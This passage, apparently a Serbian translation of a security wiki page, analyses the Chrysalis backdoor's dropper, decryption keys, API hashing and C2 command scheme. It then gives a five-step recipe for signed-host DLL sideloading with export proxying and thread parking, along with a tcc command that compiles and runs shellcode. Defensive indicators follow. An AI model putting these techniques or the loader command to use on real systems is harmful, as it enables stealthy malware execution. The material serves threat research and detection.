## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Studija slučaja: NSIS dropper + bočno učitavanje Bitdefender Submission Wizard-a (Chrysalis)

U nedavnom upadu grupe Lotus Blossom zloupotrebljen je pouzdani lanac ažuriranja za isporuku droppera upakovanog pomoću NSIS-a, koji je postavio bočno učitavanje DLL-a i sadržaje koji se u potpunosti izvršavaju u memoriji.<sup>[[13]](#references)</sup>

Tok taktika
- `update.exe` (NSIS) kreira `%AppData%\Bluetooth`, označava je kao **HIDDEN**, postavlja preimenovani Bitdefender Submission Wizard `BluetoothService.exe`, zlonamerni `log.dll` i šifrovani blob `BluetoothService`, a zatim pokreće EXE datoteku.
- Host EXE uvozi `log.dll` i poziva `LogInit`/`LogWrite`. `LogInit` učitava blob pomoću mmap-a; `LogWrite` ga dešifruje pomoću prilagođenog toka zasnovanog na LCG-u (konstante **0x19660D** / **0x3C6EF35F**, materijal ključa izveden iz prethodnog heša), prepisuje bafer dešifrovanim shellcode-om, oslobađa privremene podatke i skače na njega.
- Da bi izbegao IAT, učitavač razrešava API-je heširanjem imena izvoznih funkcija pomoću **FNV-1a osnove 0x811C9DC5 + prostog broja 0x1000193**, a zatim primenjuje avalanche mešanje u stilu Murmur-a (**0x85EBCA6B**) i poredi rezultate sa heševima ciljnih vrednosti sa dodatkom soli.

Glavni shellcode (Chrysalis)
- Dešifruje glavni modul nalik PE-u ponavljanjem operacija sabiranja/XOR-a/oduzimanja pomoću ključa `gQ2JR&9;` kroz pet prolaza, a zatim dinamički učitava `Kernel32.dll` → `GetProcAddress` da dovrši razrešavanje uvoza.
- Ponovo sastavlja nazive DLL-ova tokom izvršavanja pomoću transformacija rotiranja bitova/XOR-a za svaki znak, a zatim učitava `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Koristi drugi razrešivač koji prolazi kroz **PEB → InMemoryOrderModuleList**, obrađuje svaku izvoznu tabelu u blokovima od 4 bajta uz Murmur mešanje i poziva `GetProcAddress` samo ako heš nije pronađen.

Ugrađena konfiguracija i C2
- Konfiguracija se nalazi u ispuštenoj datoteci `BluetoothService` na **pomaku 0x30808** (veličina **0x980**) i dešifruje se pomoću RC4 ključa `qwhvb^435h&*7`, čime se otkrivaju URL za C2 i User-Agent.
- Signalni zahtevi sastavljaju profil hosta razdvojen tačkama, dodaju oznaku `4Q`, a zatim ga šifruju pomoću RC4 ključa `vAuig34%^325hGV` pre slanja preko HTTPS-a pomoću `HttpSendRequestA`. Odgovori se dešifruju pomoću RC4-a i prosleđuju na osnovu oznake (`4T` shell, `4V` izvršavanje procesa, `4W/4X` upis datoteke, `4Y` čitanje/iznošenje podataka, `4\\` deinstalacija, `4` nabrajanje diskova/datoteka i slučajevi prenosa u segmentima).
- Režim izvršavanja određuju argumenti komandne linije: bez argumenata = instalira mehanizam postojanosti (servis/ključ Run) koji upućuje na `-i`; `-i` ponovo pokreće sebe sa `-k`; `-k` preskače instalaciju i pokreće sadržaj.

Uočen alternativni učitavač
- Isti upad je instalirao Tiny C Compiler i pokrenuo `svchost.exe -nostdlib -run conf.c` iz direktorijuma `C:\ProgramData\USOShared\`, uz `libtcc.dll` u istom direktorijumu. C izvorni kod koji je dostavio napadač sadržao je shellcode, koji je kompajliran i pokrenut u memoriji, bez upisivanja PE datoteke na disk. Primer:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Ova faza kompajliranja i pokretanja zasnovana na TCC-u uvozila je `Wininet.dll` tokom izvršavanja i preuzimala shellcode druge faze sa fiksno zadatog URL-a, pružajući fleksibilan učitavač koji se predstavlja kao pokretanje kompajlera.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Učitavanje sa strane pomoću potpisanog hosta, uz posredovanje izvoza i zadržavanje niti hosta

Neki lanci učitavanja DLL-ova sa strane dodaju **inženjering stabilnosti** kako bi legitimni host ostao aktivan dovoljno dugo da uredno učita naredne faze, umesto da se sruši nakon učitavanja zlonamernog DLL-a.<sup>[[11]](#references)</sup>

Uočeni obrazac
- Postaviti pouzdani EXE pored zlonamernog DLL-a koji koristi očekivani naziv zavisnosti, kao što je `version.dll`.
- Zlonamerni DLL **posreduje za svaki očekivani izvoz** prosleđujući ga stvarnom sistemskom DLL-u (na primer `%SystemRoot%\\System32\\version.dll`), tako da razrešavanje uvoza i dalje uspeva, a host proces nastavlja da radi.
- Nakon učitavanja, zlonamerni DLL **zakrpljuje ulaznu tačku hosta** tako da glavna nit upadne u beskonačnu petlju `Sleep`, umesto da se završi ili pokrene putanje koda koje bi ugasile proces.
- Nova nit obavlja stvarni zlonamerni posao: dešifruje naziv ili putanju DLL-a sledeće faze (česti su RC4/XOR), a zatim ga pokreće pomoću `LoadLibrary`.

Зашто је ово важно
- Uobičajeno posredovanje DLL-a čuva kompatibilnost API-ja, ali ne garantuje da će host ostati aktivan dovoljno dugo za naredne faze.
- Parkiranje glavne niti u `Sleep(INFINITE)` jednostavan je način da potpisani proces ostane u memoriji dok učitavač obavlja dešifrovanje, pripremu ili pokretanje mreže u radnoj niti.
- Potraga isključivo za sumnjivim `DllMain` propušta ovaj obrazac ako se zanimljivo ponašanje dešava nakon što se zakrpi ulazna tačka host procesa i pokrene sekundarna nit.

Минимални поступак
1. Kopirajte potpisanu EXE datoteku hosta i utvrdite koju DLL datoteku učitava iz lokalnog direktorijuma.
2. Napravite proxy DLL koji izvozi iste funkcije i prosleđuje ih legitimnoj DLL datoteci.
3. U funkciji `DllMain(DLL_PROCESS_ATTACH)` napravite radnu nit.
4. Iz te niti zakrpite ulaznu tačku host procesa ili rutinu pokretanja glavne niti tako da se vrti u petlji pozivajući `Sleep`.
5. Dešifrujte naziv/konfiguraciju DLL datoteke sledeće faze i pozovite `LoadLibrary` ili ručno mapirajte sadržaj.

Odbrambeni pokazatelji
- Potpisani procesi koji učitavaju `version.dll` ili slične uobičajene biblioteke iz sopstvenog direktorijuma aplikacije umesto iz `System32`.
- Zakrpe memorije na ulaznoj tački procesa ubrzo nakon učitavanja slike, naročito skokovi/pozivi preusmereni na `Sleep`/`SleepEx`.
- Niti koje kreira proxy DLL i koje odmah pozivaju `LoadLibrary` za drugu DLL datoteku sa dešifrovanim nazivom.
- Proxy DLL datoteke koje izvoze sve funkcije, smeštene pored izvršnih datoteka dobavljača u direktorijumima za pripremu u koje se može upisivati, kao što su `ProgramData`, `%TEMP%` ili putanje do raspakovanih arhiva.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Red Canary – Uvidi iz obaveštajnih podataka: januar 2026.](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 – Eskalacija privilegija pomoću TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store – TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL otmica](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Otmica DLL datoteka u Windowsu. Jednostavan primer u C-u.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore raspoređuje novi zlonamerni softver usmeren na Evropu](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hakovanje pristupačnosti: kada se DLL otmice susretnu sa Windows pomoćnim alatkama](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [Dokaz koncepta – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Digitalni dvojnici: anatomija kampanja lažnog predstavljanja koje se razvijaju i distribuiraju Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Zajednički interesi: analiza grupa pretnji koje ciljaju vladu jedne države jugoistočne Azije](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Unutar operacije Ink Dragon: otkrivanje relejne mreže i unutrašnjeg funkcionisanja prikrivene ofanzivne operacije](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Backdoor Chrysalis: detaljna analiza alata grupe Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: lanac ZipSlip → otmica DLL-a](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Praćenje špijunskih kampanja iranske APT grupe Screening Serpens iz 2026. godine](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – element `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – element `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – element `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – element `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – element `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – element `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Brzo i žestoko: operacije grupe Nimbus Manticore tokom iranskog sukoba](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Radnje zadataka](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 cilja vlade i kritičnu infrastrukturu jugoistočne Azije](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Rekonstrukcija i otkrivanje otmice redosleda pretraživanja Windows DLL-ova pomoću Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Izrada izvornih biblioteka pomoću Native AOT-a](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Izvorni izvozi pomoću Native AOT-a](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Redosled pretraživanja biblioteka sa dinamičkim povezivanjem](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE формат](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Otkrivanje varijante SectopRAT-a ugrađene u legitimni softver](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Krađa LIGHTSHOW-a (prvi deo)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operacija FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Framework za učitavanje .NET-a zasnovan na NetamLoader XAML-u](https://securelist.com/netamloader/121676)
- [36] [ESET istraživanje – SlippyNunchucks otima mehanizam za promociju brenda Sogou metode unosa](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Jedinica 42 – QUIC i Covert: Novi RAT-ovi zasnovani na HTTP/3 ciljaju vlade jugoistočne Azije](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
